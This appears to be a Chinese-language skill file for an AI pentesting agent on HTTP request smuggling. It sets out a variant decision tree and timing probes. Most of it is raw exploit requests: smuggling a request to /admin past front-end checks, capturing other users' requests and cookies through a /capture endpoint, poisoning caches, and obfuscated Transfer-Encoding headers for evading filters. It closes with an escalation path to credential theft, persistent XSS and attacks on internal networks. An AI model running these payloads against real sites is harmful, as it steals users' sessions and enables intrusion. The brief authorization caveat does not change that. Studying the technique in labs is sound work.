---
name: http-request-smuggling
description: |
  HTTP 请求走私（HTTP Request Smuggling）方法与五变种决策树。覆盖 CL.TE / TE.CL / TE.TE / CL.0 / H2.TE 五变种、
  前后端差异指纹（超时/响应差异/时间探测 payload）、自动化（smuggler/timing 区分）、利用场景
  （走私到内部未授权 endpoint/绕前端 WAF/投毒 web cache/H2.TE 走私到内网）。触发场景：目标前后端架构
  （CDN/反代/负载均衡）、CL+TE 头同时存在、响应异常或超时、想绕前端 WAF 打后端、想抢他人请求/投毒缓存、
  H2.CE / H2.TE 前沿、CTF 走私题、PortSwigger 全套走私 lab 复盘时使用。
---

# SKILL: HTTP Request Smuggling — 五变种与利用

你处理的是"目标前后端对 Content-Length / Transfer-Encoding 处理不一致，如何构造一头双体的请求让后端把下一条请求当成我的请求体/新请求"。

**核心原则**：先判定变种（CL.TE 最常见），再用时间探测确认，最后利用。盲跑 payload 会污染其他用户请求，需授权场景。

---

## 0. QUICK START 变种判定

| 前端 | 后端 | 变种 | 关键 payload |
|---|---|---|---|
| 用 CL | 用 TE | **CL.TE** | 前端按 CL 整包转，后端按 TE 第一块切，余字节成下条请求前缀 |
| 用 TE | 用 CL | **TE.CL** | 前端按 TE 切发，后端按 CL 整收，余字节成下条前缀 |
| 两都 TE 但处理时间差 | | **TE.TE** | 混淆 TE 头让一端不认 |
| CL 有数 + 无 body | | **CL.0** | 前端以为有 body 实际空，下条请求被拼接 |
| HTTP/2 → HTTP/1 | | **H2.TE**/H2.CL | H2 转 H1 时 CL/TE 注入 |

**判定一发**（PortSwigger 法）：发两条仅末字节不同的请求，看响应是否交错/超时。见 [references/variant-detection.md](references/variant-detection.md)。

---

## 1. 变种决策树

```
前后端处理哪个优先？
├─ 前端 CL / 后端 TE   → CL.TE（最常见）
│   payload: CL 长，TE chunked 标 0 结束，后端把 CL 溢出当前块当下一请求前缀
│
├─ 前端 TE / 后端 CL   → TE.CL
│   payload: TE 标 0 结束，CL 标更长的 body，后端按 CL 读到下一请求首行
│
├─ 两端声称都支持 TE   → TE.TE
│   用混淆 TE 头让其中一端不认 TE 回退 CL：
│   Transfer-Encoding: chunked
│   Transfer-Encoding: cow
│   / xchunked / chunked\0 / 等 ~20 种混淆
│
├─ CL 头值大但无 body  → CL.0
│   前端按 CL 等更多 body（实际空），后端把下条请求并入
│
└─ HTTP/2 入口        → H2.TE / H2.CL
   H2 转 HTTP/1.1 时注入 CL/TE 头
```

## 2. 探测：时间法

发一个会让后端"挂着等更多 body"的请求，看是否超时：

### CL.TE 探测
```
POST / HTTP/1.1
Host: t
Content-Length: 4
Transfer-Encoding: chunked

1
A
0

XYZ            ← CL 说 4 字节 body，TE 说 0 结束；后端若用 TE 吃完 0\r\n，等剩余 "XYZ" 当下条请求 → 超时（不完整请求）
```
- 后端用 TE → 吃到 `0\r\n` 后把 `XYZ` 当下条请求开头，`XYZ` 不是合法请求行 → 挂起超时
- 后端用 CL → 只读 4 字节 body，正常响应，不超时

### TE.CL 探测
```
POST / HTTP/1.1
Host: t
Content-Length: 4
Transfer-Encoding: chunked

5e
GPOST / HTTP/1.1
Content-Length: 10

x=1
0

```
- 后端用 CL → 读 94 字节（含下条 `GPOST...`），正常
- 后端用 TE → 吃到 `0\r\n` 结束，`GPOST...` 成下条请求前缀 → 前缀污染（下条别人的请求被拼 `GPOST...`）

## 3. 利用场景

### 3.1 绕前端访问控制
前端按 URL path 校验权限，后端按走私后的请求 path 执行：
```
POST / HTTP/1.1
Host: t
Transfer-Encoding: chunked
Content-Length: 6

0

GET /admin HTTP/1.1
Host: t
X: x              ← 前端看 POST / 转发，后端把 GET /admin 当新请求执行（无前端 admin 校验）
```

### 3.2 抢他人请求（请求窃取）
让下一条受害用户的请求变成我请求的 body 的一部分 → 捕获其 Cookie/正文：
```
POST / HTTP/1.1
Host: t
Transfer-Encoding: chunked
Content-Length: 150

0

POST /capture HTTP/1.1
Host: t
Content-Length: 100

x=`
```
下一个用户的 `GET /...` 被当做 `POST /capture` 的 body，我能从 `/capture` 响应看到其原始请求。

### 3.3 投毒 web cache
走私一个 `GET /` 让其响应是投毒内容 → CDN 缓存该投毒 → 所有人访问 `/` 中毒。
```
0

GET /poisoned HTTP/1.1
Host: t
<投毒 header>
X:
```

### 3.4 绕前端 WAF
前端 WAF 只检第一条请求，走私第二条带 payload 的请求不经 WAF。

### 3.5 H2.TE 走私到内网
HTTP/2 → H1 降级时注入 TE，可走私到内网不暴露在外的 endpoint。

---

## 4. 混淆 TE 头（TE.TE / 绕过滤）

前端过滤 `Transfer-Encoding: chunked` 字符串时，用 ~20 种变体让一端认一端不认：

```
Transfer-Encoding: chunked, cow
Transfer-Encoding: cow, chunked
Transfer-Encoding: chunked
Transfer-Encoding: cow       (双 TE 行)
Transfer-Encoding: xchunked
Transfer-Encoding : chunked  (空格)
Transfer-Encoding: chunked\r\nTransfer-Encoding: cow
Transfer-Encoding: chunked\x0b  (VT)
Transfer-Encoding: chunked\0
X: \nTransfer-Encoding: chunked  (header folding)
Transfer-Encoding: chunked ,cow
```
逐个试，看哪个让前端按 CL / 后端按 TE（或反过来）。

---

## 5. 升级路径

```
确认走私可行？
├─ 走私到 admin/actuator/未授权 endpoint → Level 3-1（看落点）
├─ 抢 Cookie/session → Level 3 凭据 → 横向
├─ 投毒缓存 → 持久化 XSS/malware 下发
├─ 绕 WAF → 配合 SQLi/SSTI/RCE 接口
└─ H2.TE 走私到内网服务 → SSRF 打内网（回指 ssrf skill）
```

---

## 必须避免的坑

1. **盲跑会污染其他用户请求** — 走私是"借下一条请求"，生产/SRC 环境会误伤他人，仅授权测试环境跑。
2. **探测用时间法最稳** — 直接看响应内容易因缓存/CDN 误判，时间超时是判定后端分支的最硬信号。
3. **CDN 可能两端都不认 TE** — 现代云 CDN 多禁 TE，走私可行性要实测。
4. **HTTP/2 端到端不可走私** — 全链 H2 无 CL/TE 歧义；只有 H2→H1 降级点才有 H2.TE。
5. **CL.0 对 keep-alive 敏感** — 连接复用是前提，连接关闭则走私不成立。
6. **burp 默认会更新 Content-Length** — 用 Repeater 关掉 "Update Content-Length" 选项，否则 payload 被自动改。

## Reference 文件使用指南

| 场景 | 读取文件 | 触发条件 |
|---|---|---|
| 五变种探测 payload + 时间/报错判定矩阵 | `references/variant-detection.md` | 要实测某变种是否成立 |
| 利用场景详解（绕权限/抢请求/投毒/绕WAF/H2） | `references/exploitation.md` | 变种成立，要落地利用 |
| 本地 PAT 语料 Request Smuggling | `../payloads-all-the-things/references/Request Smuggling/README.md` | 需要更多混淆 TE 变体/CVE 链 |

## 与其他 skill 的关系

- 走私往往为打内网/绕前控 → `ssrf-server-side-request-forgery`
- 抢到的 Cookie/session → `jwt-oauth-token-attacks`、凭据横向 → `intranet-pentest`
- 投毒缓存配 XSS → XSS 类（payloads-all-the-things/XSS Injection）
- actuator/未授权 endpoint → `known-product-exploit`（Spring Boot actuator）
- 全方法学路由 → `pentest-playbook`
